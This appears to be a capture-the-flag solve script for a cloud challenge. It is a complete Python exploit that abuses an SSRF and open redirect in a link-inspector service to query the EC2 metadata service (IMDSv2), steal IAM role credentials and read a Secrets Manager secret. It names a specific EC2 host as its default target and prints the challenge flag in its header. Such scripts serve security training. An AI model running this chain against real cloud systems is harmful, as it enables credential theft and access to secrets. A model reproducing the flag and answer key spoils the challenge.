#!/usr/bin/env python3
"""
Machine Room: Directory Services (SCC Final Round, Cloud -- Advanced+)

Chain:
  continuity-panel peer -> WARDEN Link Inspector (SSRF, open redirect)
  -> IMDSv2 -> IAM InspectorRole
  -> Secrets Manager 'warden/relay/diagnostic-clearance' read "by prefix, not by
     name" -> flag{f00th0ld_pr0_4c396aeac6}

Why "by prefix, not by name":
  The inline policy grants GetSecretValue on the secret ARN *with* its random
  6-char suffix (arn:...:secret:warden/relay/diagnostic-clearance-wEm9gT).  IAM
  matches that policy only when the resource name carries that exact suffix; the
  secret must be addressed by its bare NAME (prefix) for the policy to line up.
  The secret is per-instance, so read it live.

Usage:
  python3 solve.py --foothold ec2-44-250-146-84.us-west-2.compute.amazonaws.com
  python3 solve.py --access-key ... --secret-key ... --session-token ...
"""
import argparse
import datetime
import hashlib
import hmac
import json
import urllib.parse
import urllib.request

DEFAULT_FOOTHOLD = "ec2-44-250-146-84.us-west-2.compute.amazonaws.com"
SECRET_NAME = "warden/relay/diagnostic-clearance"
REGION = "us-west-2"


# ---- Link Inspector SSRF (foothold) -----------------------------------------

def inspect(foothold, method, target, headers=None):
    payload = {"method": method, "url": target, "headers": headers or {}}
    req = urllib.request.Request(
        "http://%s/inspect" % foothold, data=json.dumps(payload).encode(),
        method="POST", headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())


def ssrf(foothold, target, headers=None, method="GET"):
    return inspect(foothold, method,
                   "http://updates.warden.internal/trusted/redirect?target=" + target,
                   headers=headers)


def get_iam_creds(foothold):
    tok = ssrf(foothold, "http://169.254.169.254/latest/api/token",
               headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
               method="PUT")["body"].strip()
    role = ssrf(foothold, "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                headers={"X-aws-ec2-metadata-token": tok})["body"].strip()
    creds = json.loads(ssrf(foothold,
                            "http://169.254.169.254/latest/meta-data/iam/security-credentials/" + role,
                            headers={"X-aws-ec2-metadata-token": tok})["body"])
    return creds["AccessKeyId"], creds["SecretAccessKey"], creds["Token"]


# ---- minimal AWS SigV4 (Secrets Manager GetSecretValue / ListSecrets) --------

def _sign(access, secret, token, service, host, path, query, body):
    t = datetime.datetime.utcnow()
    amzdate = t.strftime("%Y%m%dT%H%M%SZ")
    datestamp = t.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(body).hexdigest()
    canonical_headers = (f"host:{host}\n"
                         f"x-amz-date:{amzdate}\n"
                         f"x-amz-security-token:{token}\n")
    signed_headers = "host;x-amz-date;x-amz-security-token"
    canonical_request = "\n".join(["POST", path, query, canonical_headers,
                                   signed_headers, payload_hash])
    scope = f"{datestamp}/{REGION}/{service}/aws4_request"
    sts = "\n".join(["AWS4-HMAC-SHA256", amzdate, scope,
                     hashlib.sha256(canonical_request.encode()).hexdigest()])
    def _h(k, m): return hmac.new(k, m.encode(), hashlib.sha256).digest()
    k = _h(("AWS4" + secret).encode(), datestamp)
    k = _h(k, REGION); k = _h(k, service); k = _h(k, "aws4_request")
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    auth = (f"AWS4-HMAC-SHA256 Credential={access}/{scope}, "
            f"SignedHeaders={signed_headers}, Signature={sig}")
    return {"Authorization": auth, "X-Amz-Date": amzdate,
            "X-Amz-Security-Token": token, "Content-Type": "application/x-amz-json-1.1",
            "X-Amz-Target": "secretsmanager.%s" % service.split(".")[-1]}


def secrets_call(access, secret, token, action, payload):
    host = f"secretsmanager.{REGION}.amazonaws.com"
    body = json.dumps(payload).encode()
    headers = _sign(access, secret, token, "secretsmanager", host, "/", "", body)
    headers["X-Amz-Target"] = "secretsmanager." + action
    req = urllib.request.Request(f"https://{host}/", data=body, headers=headers,
                                 method="POST")
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())


def solve(foothold=None, creds=None):
    if creds is None:
        print("[*] foothold SSRF -> IMDSv2 -> IAM creds")
        creds = get_iam_creds(foothold)
    access, secret, token = creds
    # discover the secret by bare name (ListSecrets), then read it by prefix
    print("[*] listing secrets (discovery)")
    try:
        listed = secrets_call(access, secret, token, "ListSecrets", {})
        names = [s["Name"] for s in listed.get("SecretList", [])]
        print("[*] secrets:", names)
    except Exception as e:  # noqa
        print("[*] ListSecrets unavailable:", e)
    # read the clearance by bare NAME (prefix), not the suffixed ARN
    val = secrets_call(access, secret, token, "GetSecretValue",
                       {"SecretId": SECRET_NAME})["SecretString"]
    return val


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--foothold", default=DEFAULT_FOOTHOLD)
    ap.add_argument("--access-key")
    ap.add_argument("--secret-key")
    ap.add_argument("--session-token")
    a = ap.parse_args()
    creds = None
    if a.access_key and a.secret_key and a.session_token:
        creds = (a.access_key, a.secret_key, a.session_token)
    flag = solve(a.foothold, creds)
    print(f"[+] FLAG: {flag}")
